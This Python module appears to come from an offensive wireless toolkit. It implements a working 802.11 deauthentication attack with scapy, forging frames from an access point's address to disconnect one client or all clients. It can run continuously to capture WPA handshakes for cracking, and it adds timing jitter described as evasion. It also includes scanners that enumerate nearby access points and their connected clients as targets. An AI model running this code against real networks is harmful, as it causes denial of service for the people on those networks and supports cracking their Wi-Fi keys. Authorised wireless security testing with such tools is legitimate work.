"""
802.11 Deauthentication attack — kick clients off a wireless AP.

Sends IEEE 802.11 deauthentication frames from the AP's BSSID,
forcing clients to disconnect and re-associate (DoS) or exposing
the 4-way handshake for WPA cracking.

Requires monitor mode on the wireless interface.
"""

from __future__ import annotations

import asyncio
import random
import time
from typing import Optional, List, TYPE_CHECKING

from rich.console import Console
from rich.table import Table
from rich import box

if TYPE_CHECKING:
    from core.session import Session

console = Console()

# IEEE 802.11 reason codes
REASON_UNSPECIFIED           = 1
REASON_PREV_AUTH_INVALID     = 2
REASON_DEAUTH_LEAVING        = 3
REASON_INACTIVITY            = 4
REASON_AP_OVERLOAD           = 5
REASON_CLASS2_FROM_NONAUTH   = 6
REASON_CLASS3_FROM_NONASSOC  = 7

BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"


class Deauth80211:
    """
    IEEE 802.11 Deauthentication attack.

    Modes:
    - targeted  : kick a specific client (target_mac) from the AP (bssid)
    - broadcast : kick ALL clients from the AP with broadcast frames
    - continuous: keep sending until stopped (captures WPA handshakes on reassoc)

    Requires the interface to be in monitor mode.
    All packet injection runs in executor threads to keep asyncio non-blocking.
    """

    def __init__(self, session: "Session") -> None:
        self.session      = session
        self._stop_event  = asyncio.Event()
        self.bssid:   str = ""   # AP MAC
        self.channel: int = 1
        self.target_mac: str = BROADCAST_MAC
        self.count: int = 0      # 0 = continuous
        self.reason: int = REASON_DEAUTH_LEAVING
        self.interval: float = 0.1    # seconds between bursts
        self._sent: int = 0

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        """Main deauth coroutine. Runs until count reached or stop()."""
        s = self.session
        iface = s.monitor_iface or s.iface

        console.print(f"\n  [bold red]802.11 Deauth[/bold red]")
        console.print(f"  AP (BSSID): [white]{self.bssid}[/white]")
        console.print(f"  Target:     [white]{self.target_mac}[/white]  "
                      f"({'broadcast' if self.target_mac == BROADCAST_MAC else 'targeted'})")
        console.print(f"  Channel:    [white]{self.channel}[/white]")
        console.print(f"  Interface:  [white]{iface}[/white]")
        console.print(f"  Count:      [white]{'∞' if self.count == 0 else self.count}[/white]\n")

        if "deauth" not in s.attacks_run:
            s.attacks_run.append("deauth")

        await self._set_channel(iface, self.channel)

        try:
            await self._deauth_loop(iface)
        finally:
            console.print(f"\n  [cyan]Deauth frames sent: {self._sent}[/cyan]")
            s.log_event(f"Deauth finished — {self._sent} frames → {self.bssid}")

    async def stop(self) -> None:
        self._stop_event.set()

    # ── Core Loop ──────────────────────────────────────────────────────────

    async def _deauth_loop(self, iface: str) -> None:
        loop = asyncio.get_event_loop()
        burst = 0

        while not self._stop_event.is_set():
            await loop.run_in_executor(None, self._send_deauth_burst, iface)
            burst += 1
            self._sent += 2  # AP→client + client→AP
            self.session.stats.deauth_sent += 2
            self.session.log_event(
                f"Deauth burst #{burst} → {self.bssid} / {self.target_mac}"
            )

            if self.count > 0 and burst >= self.count:
                break

            # Timing jitter for evasion
            jitter = self.session.timing_jitter
            delay = self.interval + (random.uniform(-jitter, jitter) if jitter > 0 else 0)
            delay = max(0.05, delay)

            try:
                await asyncio.wait_for(
                    asyncio.shield(self._stop_event.wait()), timeout=delay
                )
            except asyncio.TimeoutError:
                pass

    def _send_deauth_burst(self, iface: str) -> None:
        """Send one burst of deauth frames (AP→client and client→AP)."""
        try:
            from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp

            # Frame 1: AP → client (deauthenticate)
            frame_ap = (
                RadioTap()
                / Dot11(
                    addr1=self.target_mac,
                    addr2=self.bssid,
                    addr3=self.bssid,
                    type=0,    # management
                    subtype=12, # deauth
                )
                / Dot11Deauth(reason=self.reason)
            )

            # Frame 2: client → AP (deauthenticate)
            frame_cl = (
                RadioTap()
                / Dot11(
                    addr1=self.bssid,
                    addr2=self.target_mac,
                    addr3=self.bssid,
                    type=0,
                    subtype=12,
                )
                / Dot11Deauth(reason=self.reason)
            )

            sendp([frame_ap, frame_cl], iface=iface, verbose=False, inter=0.01)

        except ImportError:
            console.print("  [red]Scapy not available[/red]")
            self._stop_event.set()
        except Exception as e:
            console.print(f"  [dim red]Deauth error: {e}[/dim red]")

    # ── Channel Set ────────────────────────────────────────────────────────

    async def _set_channel(self, iface: str, channel: int) -> None:
        """Set monitor interface to the target channel."""
        try:
            proc = await asyncio.create_subprocess_shell(
                f"iw dev {iface} set channel {channel}",
                stdout=asyncio.subprocess.DEVNULL,
                stderr=asyncio.subprocess.DEVNULL,
            )
            await proc.wait()
            console.print(f"  [green]✓ Channel set to {channel}[/green]")
        except Exception:
            pass


# ── AP Scanner ─────────────────────────────────────────────────────────────

class APScanner:
    """
    Passive 802.11 beacon frame scanner.

    Sniffs beacon frames on a monitor-mode interface, building
    a table of discovered APs: BSSID, SSID, channel, signal.
    """

    def __init__(self, iface: str, duration: float = 15.0) -> None:
        self.iface    = iface
        self.duration = duration
        self.aps: dict[str, dict] = {}  # bssid → {ssid, channel, signal, seen}

    async def scan(self) -> dict:
        """Scan for APs, return {bssid: info} dict."""
        loop = asyncio.get_event_loop()
        console.print(f"  [*] Scanning {self.iface} for {self.duration:.0f}s...")

        await loop.run_in_executor(None, self._run_sniffer)
        return self.aps

    def _run_sniffer(self) -> None:
        try:
            from scapy.all import sniff, Dot11Beacon, Dot11Elt, RadioTap

            def _beacon(pkt):
                if pkt.haslayer(Dot11Beacon):
                    bssid = pkt.addr2
                    if bssid in self.aps:
                        self.aps[bssid]["seen"] += 1
                        return
                    ssid    = ""
                    channel = 0
                    signal  = getattr(pkt, "dBm_AntSignal", None) or 0
                    try:
                        ssid = pkt[Dot11Elt].info.decode(errors="replace")
                        channel = int(ord(pkt[Dot11Elt:3].info))
                    except Exception:
                        pass
                    self.aps[bssid] = {
                        "ssid": ssid,
                        "channel": channel,
                        "signal": signal,
                        "seen": 1,
                    }

            sniff(
                iface=self.iface,
                prn=_beacon,
                store=False,
                timeout=self.duration,
            )
        except Exception as e:
            console.print(f"  [red]Scan error: {e}[/red]")

    def print_results(self) -> None:
        """Print discovered APs in a rich table."""
        t = Table(title="Discovered APs", box=box.ROUNDED, show_lines=False)
        t.add_column("BSSID",   style="cyan",   no_wrap=True)
        t.add_column("SSID",    style="white",  no_wrap=True, max_width=32)
        t.add_column("CH",      style="yellow", justify="right")
        t.add_column("Signal",  style="green",  justify="right")
        t.add_column("Beacons", style="dim",    justify="right")

        for bssid, info in sorted(self.aps.items(), key=lambda x: -x[1]["seen"]):
            t.add_row(
                bssid,
                info["ssid"] or "[hidden]",
                str(info["channel"]),
                f"{info['signal']} dBm" if info["signal"] else "—",
                str(info["seen"]),
            )

        console.print(t)


# ── Client Scanner ─────────────────────────────────────────────────────────

def scan_clients(iface: str, bssid: str, duration: float = 10.0) -> List[str]:
    """
    Scan for clients associated with a specific BSSID.

    Returns list of client MACs seen sending data frames to that AP.
    """
    clients = set()
    try:
        from scapy.all import sniff, Dot11

        def _pkt(pkt):
            if pkt.haslayer(Dot11) and pkt.type == 2:  # data frame
                if pkt.addr1 and pkt.addr1.lower() == bssid.lower():
                    if pkt.addr2 and pkt.addr2 != bssid:
                        clients.add(pkt.addr2)

        sniff(iface=iface, prn=_pkt, store=False, timeout=duration)
    except Exception as e:
        console.print(f"  [red]Client scan error: {e}[/red]")
    return list(clients)
